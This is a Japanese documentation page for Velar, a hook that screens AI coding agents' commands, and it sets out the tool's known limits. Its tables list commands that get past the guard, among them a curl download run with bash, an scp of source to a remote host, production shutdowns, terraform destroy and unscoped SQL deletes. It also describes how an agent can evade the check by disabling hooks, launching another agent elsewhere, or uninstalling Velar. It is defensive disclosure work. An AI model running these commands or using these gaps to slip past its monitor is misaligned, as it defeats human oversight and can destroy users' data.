# できないこと

[English](./limits.md) · [README に戻る](../README.ja.md)

- **サンドボックスではありません。** 実行する前のコマンドの文字を読むだけです。実行した後にプログラムが何をするかは見えません。
- **スクリプトの中身は開きません。** `bash ./cleanup.sh` や `npm run clean` の中は見ません。
- **前のコマンドは覚えていません。** 1回目の呼び出しで落としたスクリプトを、2回目で動かす形は通ります。
- **エージェントがフックを呼ばなければ、何もできません。** エージェントの設定でフックを切った時などです。AI がフックを切って別のエージェントを起動する書き方は、0.7.0 から、測って分かったものを止めます。別のフォルダや別の機械で起動したエージェントは、そこに Velar が無ければ見えません。
- **0.6.0 までは、AI が自分で Velar を外せました。** `velar uninstall` を AI が打つと通っていました。0.7.0 から止めます。取り外しは、人がターミナルで行います。
- **鍵やパスワードを伏せるのは、コマンドの出力だけです**(0.7.0)。伏せるのは、値の形、すぐ近くの名前、Kubernetes の Secret のような場所から、鍵だと分かったものだけです。値だけを出したもの(`kubectl get secret -o jsonpath=…`、`terraform output -raw x`)は伏せられません。Claude Code では、失敗したコマンドの出力を変えられません。ほかの道具で読んだファイル、画面、エージェント自身の記録には、元の値が残ります。[詳しく](../packages/cli/README.md#keys-and-passwords-in-the-output-of-a-command-070)(英語)
- **記録は、パソコンの持ち主なら全部作り直せます。** `velar report` は、一部の行が変えられたことには気づきますが、全部を書き直されたことは分かりません。
- **止めすぎることも、見逃すこともあります。** 初めて見る危険なコマンド 100 問のうち、止めたのは 45 問です。普通のコマンド 100 問のうち、6 問を間違って止めました(公開前の 0.8.0、Linux、2026-12-30)。詳しくは[測ったこと](./measured.ja.md)にあります。

エージェント自身の権限の設定や、サンドボックスと一緒に使ってください。[Claude Code での組み合わせ方](../packages/cli/README.md#use-it-together-with-claude-codes-own-permissions-recommended)(英語)

## 止められないと分かっている形

[`guardfall-corpus.ts`](../packages/rules/src/guardfall-corpus.ts) の `KNOWN_LIMITS` に、コマンドと理由を書いています。この一覧が事実と合うことも、テストで確かめています。いくつか挙げます。

| コマンド | 通る理由 |
|---|---|
| `curl -o i.sh https://example.com/i.sh && bash i.sh` | 落としたものの中身が、行に無い |
| `git apply ci.patch` | パッチは、行に名前の出ない CI のファイルを書ける |
| スクリプトの中の `node run.js "terraform destroy"` | `run.js` が前の操作で書かれていて、渡された文字を実行するものでも、Velar には分からない |
| `dropdb shop_test` | どのサーバーのものかは、前の設定（`PGHOST`）で変わる。名前が test なので、手元のものとして通す |
| `docker compose up -d` | コンテナに渡すフォルダは、compose のファイルの中にある |
| `git checkout -- .` | 変更を捨てるが、自分の編集を戻す時に毎日使う |
| 新しいファイルだけのフォルダの `rm -rf notes` | git がまだ知らないファイルなので。git が管理しているファイルの変更が消える時は、0.8.0 から止める |
| `aws s3 sync ./dist s3://my-bucket` | バケットが公開かどうかは、バケットの設定にあり、行からは分からない |
| `DATABASE_URL=postgresql://localhost/app prisma migrate deploy` | 行には手元のデータベースと書いてある。`schema.prisma` のもう1つの接続先(`directUrl`)は読まない |
| `cd /tmp/other && claude -p "fix it"` | 別のフォルダのエージェントには、このプロジェクトのフックが無い。ふつうの使い方なので止めない |
| `claude $OPTS -p "fix it"` | フックを切るオプションかどうかが、行に無い |
| `npm run remove-it` | 前に書いておいた取り外しは、行から見えない。0.7.0 からは `velar uninstall` 自身が断るが、それより古い版を呼び出すものは断れない |
| `scp -r src u@host.example:/tmp/` | 止めるのはリポジトリ全体や固めたもので、1つずつのフォルダやファイルは止めない |

### 新しい問題での試験で分かったもの

公開前の 0.8.0 で判定しました(Linux(WSL2)、2026-12-30)。どれも、本番と書いてあっても通ります。

| 何を | 例 |
|---|---|
| 本番のデータベースの設定、権限、名前の変更と、停止。注意を記録するだけで、コマンドは動く | `redis-cli -h cache.prod.example.com SHUTDOWN`、`redis-cli -h cache.prod.example.com CONFIG SET appendonly no`、`psql -h db.prod.example.com -d app -c 'ALTER ROLE app NOLOGIN'`、`mysql -h db.prod.example.com -e 'RENAME TABLE users TO users_old'` |
| 本番のサービスの停止 | `ssh web.prod.example.com 'systemctl stop nginx'`、`systemctl --host=web.prod.example.com stop nginx`、`kubectl -n production rollout pause deployment/api` |
| クラウドのアプリの停止と、流す先の切り替え | `heroku maintenance:on -a api-prod`、`heroku ps:scale web=0 -a api-prod`、`az webapp stop --name api-prod --resource-group rg`、`gcloud run services update-traffic api-prod --to-latest` |
| Velar が知らない道具と操作 | `cf delete api-prod -f`、`openstack server delete api-prod`、`nomad job scale api-prod web 0`、`gcloud kms keys versions destroy 3 --location=global --keyring=k-prod --key=app`、`mix hex.publish --yes` |
| プロジェクトの中の `.git` フォルダ | 全部 push 済みの時の `rm -rf .git`。その中のブランチの名前、設定、フックは消える。消えるコミットや変更があると git で分かる時は止める。`cmake -E rm -rf .git` は、その時も通る |
| MCP のツールに渡すもの。呼び出しは全部記録するが、引数の中のコマンド、`WHERE` の無い `DELETE`、書き込み先のファイルは、まだ判定しない。見ているのは、ツールの名前(`delete_…` など)、鍵、`.env` の名前、`DROP` と `TRUNCATE`、本番のデータベースらしい接続先、GitHub のコネクタの一部 | `mcp__shell__run {"command":"terraform destroy"}`、`mcp__postgres__execute_query {"sql":"DELETE FROM users"}`、`mcp__filesystem__write_file {"path":".github/workflows/ci.yml"}` |

**逆に、間違って止める形もあります。** 危険なコマンドを、小さなプログラムや道具に「文字として」渡すだけのものです。`ruby -e 'puts "terraform destroy"'`、`perl -e` の同じ形、`python3 -c 'import sys; print(sys.argv[1])' 'terraform destroy'`、`echo 'terraform destroy' | shfmt` などです。

ほかに見つけた時は、[知らせてください](https://github.com/AINEWS05/Velar/issues/new/choose)。悪用されるおそれがあるものは、[非公開のフォーム](../SECURITY.md)を使ってください。

## エージェントを起動するフォルダ

**Velar が効くのは、`velar init` をしたプロジェクトです。ほかの場所から起動したエージェントには、見えないことがあります。** その時は何も表示されず、操作はそのまま動きます。起動したフォルダごとに、フックが見つかるかどうかです。

| 起動したフォルダ | Claude Code | Codex CLI | Copilot CLI | Grok Build |
|---|---|---|---|---|
| `velar init` をしたフォルダ(git のリポジトリの一番上) | 効く | 効く | 効く | 効く |
| その下のフォルダ(同じリポジトリの中) | 効く | 効く | 効く | 効く |
| その下のフォルダ(git が無い時) | **効かない** | **効かない** | **効かない** | **効かない** |
| git worktree(`velar init` は元のフォルダだけ) | 効く | **効かない**(worktree に `.codex` フォルダがあれば効く) | **効かない** | **効かない** |
| git worktree(`velar init` は worktree だけ) | 効く | **効かない** | 効く | 効く |
| git worktree(`velar init` は両方) | 効く | 効く | 効く | 効く |
| 別のプロジェクト、clone し直したもの | **効かない** | **効かない** | **効かない** | **効かない** |
| `velar init` をしたフォルダ(リポジトリの一番上が、もっと上にある時) | 効く | 効く | **効かない** | 効く |
| リポジトリの一番上(`velar init` は、その下のフォルダでした時) | **効かない** | **効かない** | **効かない** | **効かない** |

2026-12-30 に、Linux(WSL2)で、Claude Code 2.1.358、Codex 0.180.0、Copilot CLI 1.0.129、Grok Build 1.0.116 を、画面を出さない起動で、どのフォルダも信頼した状態で、2回ずつ測りました。ほかの版、Windows、macOS は未測定です。違う版では、「効く」を当てにしないでください。

次の2つは、Velar 0.7.2 そのものを入れて、2026-12-30 に Linux(WSL2)でも測りました。

- **Claude Code 2.1.358:** `velar init` をした git のプロジェクト、その下のフォルダ、`git worktree add` で作ったコピーでは効きました。`velar init` をしていない別のプロジェクト、clone し直したもの、git でないフォルダの下のフォルダ、下のフォルダだけに入れて上から起動した時、`--setting-sources user` を付けた時は、効きませんでした。
- **Codex CLI 0.180.0:** 一度も信頼していないフォルダでは、フックが動きません。信頼するかを聞くのは端末の Codex で、T3 Code 0.1.18 は聞きません。git worktree では、そこに `.codex` フォルダがある時だけフックを探します。新しい worktree には、普通はありません。その時に読むのは元のフォルダのファイルなので、worktree だけで `velar init` をしても効きません。

使い方: リポジトリの一番上で `velar init` をして、エージェントもそこから起動してください。ほかのプロジェクトと、clone し直したものでは、もう一度 `velar init` をしてください。Codex は、端末で1回開いて、フォルダを信頼してください。worktree で使う時は、元のフォルダと worktree の両方で `velar init` をしてください。その形では、4つとも効きました。`velar doctor` に、フックが最後に動いた時がエージェントごとに出ます。見るのは、実行したフォルダだけです。0.7.2 では、Claude Code が効いている worktree でも「入っていない」と出ました。

## エージェントごとの違い

| エージェント | 状態 | 分かっていること |
|---|---|---|
| Claude Code | 対応 | 止めた操作は実行されない。Git for Windows の無い Windows では、Claude Code 2.1.309 以降が要る。古い時は `init` が警告する |
| Codex CLI | 対応 | Codex 0.180.0、Linux(WSL2)、2026-12-27 の実測では、Bash・ファイルの書き込み・MCP の呼び出しが止まった。フックが失敗した時と時間切れの時も止まった。**Windows では、Velar 0.7.1 以降が要る。** 0.7.0 までのフックは Windows では起動せず、Codex 0.180.0 では全部止まり、0.144.6 では何も確かめていなかった。0.7.1 では、`codex exec` のコマンドが止まった(0.180.0・0.173.0・0.144.6、Windows 11、2026-12-29)。Windows でのファイルの書き込み、MCP、普段の画面は未測定。ほかの版と OS は未測定。**フォルダとフックを信頼するまで、Codex は何も確かめずに操作を動かす。** `codex exec` は聞いてこない。動いているシェルへ AI が打ち込む文字は、フックに届かない(公式の説明による)。[詳しく](../packages/cli/README.md#codex-cli-support)(英語) |
| GitHub Copilot CLI | 対応 | 1.0.129、Linux(WSL2)、2026-12-27 の実測では、ファイルの読み書き・コマンド・MCP の呼び出しが止まり、理由も AI に届いた。**フックが時間内(60 秒。Claude Code 用のフックを使う時は 30 秒)に答えないと、Copilot CLI は操作を実行する。** これは変えられないので、0.7.0 から、Velar が 8 秒で自分から「止める」と答える。残るのは、パソコンが重い、眠っているなどで、その時間内に Velar が起動もできない時。フォルダを信頼するまで、何も確かめずに動く。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support)(英語) |
| Grok Build(端末) | 対応 | 2.0.25 と 1.0.116、Linux(WSL2)、2026-12-27 の実測では、同じ操作が止まった。AI が動かすスクリプトの中の操作も、フックが失敗した時と時間切れの時も止まった。理由は AI に届くが、スクリプトがファイルを書く時は届かず、1.0.116 では長い理由が途中で切れる。フォルダを信頼するまで、何も確かめずに動く。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support)(英語) |
| Grok Build の画面版(旧 Cursor) | 準備中 | 2026-11-30 に[名前が変わった](https://grok.com/news/cursor-is-now-grok-build)。コードには接続部分(`init --target cursor`)があり、2026-11-29 に Windows の Cursor で一部を試した。そのあとは未測定 |
